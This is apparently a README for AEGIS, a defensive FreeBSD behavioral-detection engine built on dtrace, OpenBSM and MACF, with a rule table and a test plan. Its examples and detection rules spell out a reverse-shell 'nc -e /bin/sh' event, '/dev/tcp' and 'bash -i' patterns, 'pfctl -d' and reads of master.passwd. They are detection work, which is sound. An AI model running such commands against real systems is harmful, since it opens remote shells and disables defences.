# AEGIS Behavioral Engine — the FreeBSD Falco equivalent

Version 9.1.0 · v5 · Built and engineered by Piexed Inc Core Engineer.

Falco and Tracee depend on Linux eBPF. FreeBSD has no eBPF. AEGIS replaces
that path with **dtrace + OpenBSM audit + MACF**, consumed by a small Rust
engine. Same goal: behavioral detection, not signatures.

Code: `src/aegis-behavior/` (std only, `#![forbid(unsafe_code)]`).
Probes: `config/dtrace/aegis.d`. Audit: `config/audit/aegis_audit.conf`.

---

## 1. The FreeBSD path

```
 kernel events
   ├── dtrace: syscall:::entry, proc:::exec, io:::start
   ├── OpenBSM: /var/audit/auditpipe (EXEC, AA, AD, FM, PC)
   └── MACF: kernel policy hooks (deny/allow events, MAC framework)
        │
        v
 aegis-behavior (Rust, std only)  ── rule match ──>  JSONL alerts
        │                                              │
        ├── aegis-core incident chain (hash-chained)    ├── Wazuh agent
        └── Wazuh / SIEM export                         └── Shield panel
```

- **dtrace** gives syscall and process events without a kernel module.
- **OpenBSM** gives audited security events with `auid` (login identity),
  which is what makes privilege abuse detectable.
- **MACF** (MAC framework) enforces kernel-level policy; AEGIS uses
  `mac_portacl`, `mac_bsdextended`, `mac_partition`.
- The Rust engine is userspace and fail-safe: if it dies, audit and pf still
  run. It never blocks a process by itself; containment is aegis-core's job.

---

## 2. Event format

One event per line:

```
dtrace: proc:::exec pid=1234 ppid=900 uid=1000 comm=sh args=nc -e /bin/sh 10.0.0.1 4444
audit: event=EXEC pid=77 uid=0 auid=1001 exe=sh args=id
audit: pid=14 uid=0 comm=ee path=/etc/rc.conf
```

- Leading token is the source (`dtrace`, `audit`, `core`).
- Optional probe token.
- `key=value` pairs. `args=` swallows the rest of the line.
- OpenBSM aliases are normalised: `exe` → `comm`, `name` → `path`.

---

## 3. Rules (10)

| Rule | Severity | What it catches |
|---|---|---|
| `web_to_shell` | critical | nginx/httpd/php/node spawns a shell (webshell / RCE) |
| `reverse_shell` | critical | `nc -e`, `/dev/tcp/`, `socat exec:`, `bash -i >&` |
| `privilege_abuse` | high | uid 0 action by a non-root `auid` |
| `kernel_module_load` | high | `kldload` (rootkit persistence) |
| `persistence_write` | high | `/etc/rc.conf`, `crontab`, `loader.conf`, rc.d |
| `critical_file_write` | critical | `master.passwd`, `sudoers`, `pf.conf`, kernel |
| `security_control_tamper` | critical | `pfctl -d`, stop audit/Wazuh/aegis-core |
| `boot_config_injection` | high | append to `loader.conf` via `tee`/`>>` |
| `credential_access` | critical | non-root read of `/etc/master.passwd` |
| `removable_exec` | medium | execution from `/media` or `/mnt/usb` |

Rules are deterministic and unit-tested. No ML here; ML scoring is a separate
layer in aegis-core.

---

## 4. Run it

```sh
# Build and test
cd src/aegis-behavior && cargo test

# Self-check
./target/release/aegis-behavior check
./target/release/aegis-behavior rules

# Replay a captured feed (exit code 2 if alerts)
./target/release/aegis-behavior replay ../../tests/behavior-events.log

# Live: pipe dtrace + auditpipe into the engine
dtrace -s /usr/local/share/aegis/aegis.d | ./aegis-behavior watch
# second terminal:
cat /var/audit/auditpipe | ./aegis-behavior watch
```

In production, run it as an rc.d service under a supervised wrapper and write
JSONL to `/var/log/aegis/behavior.jsonl`. Wazuh reads that file and raises
rules 100100–100105 (`config/wazuh/aegis_rules.xml`).

---

## 5. Integration with aegis-core

- aegis-behavior detects and emits. It does not jail or kill.
- aegis-core consumes alerts, applies containment (Capsicum jail, ZFS freeze,
  egress block), and writes the hash-chained incident log.
- Assume-Breach Mode exports alerts to the SIEM (`syslog+tls`/`https`).
- Audit records are written even when an override is active (rule 14).

---

## 6. Evidence and limits

Evidence in this repo:

- 12 unit tests pass (`cargo test`).
- `tests/behavior-events.log` replays to 6 alerts (verified in
  `scripts/aegis-v5-verify.sh`).

Honest limits:

- **dtrace can be disabled by root.** If root is compromised and dtrace is
  unloaded, userspace detection weakens. OpenBSM + MACF + remote SIEM are the
  backstop.
- **Userland events can be lost** under extreme load. Buffer to disk and
  monitor drops.
- **No kernel-level enforcement here.** MACF does enforcement; the engine is
  visibility and escalation.
- **Firmware and hardware implants are below this layer.** See `docs/LIMITS.md`.
- **FreeBSD only.** The probes do not run on Linux.

---

## 7. Test plan

| Test | Pass criteria |
|---|---|
| Unit tests | 12/12 pass |
| Replay fixture | 6 alerts, exit 2 |
| Live exec | `sh -c id` under nginx triggers `web_to_shell` |
| Reverse shell | `bash -i >& /dev/tcp/...` triggers `reverse_shell` |
| Module load | `kldload` triggers `kernel_module_load` |
| Audit tamper | `pfctl -d` triggers `security_control_tamper` |
| Wazuh | rule 100100–100105 fire on the manager |
| Fail-safe | kill the engine; audit + pf keep running |
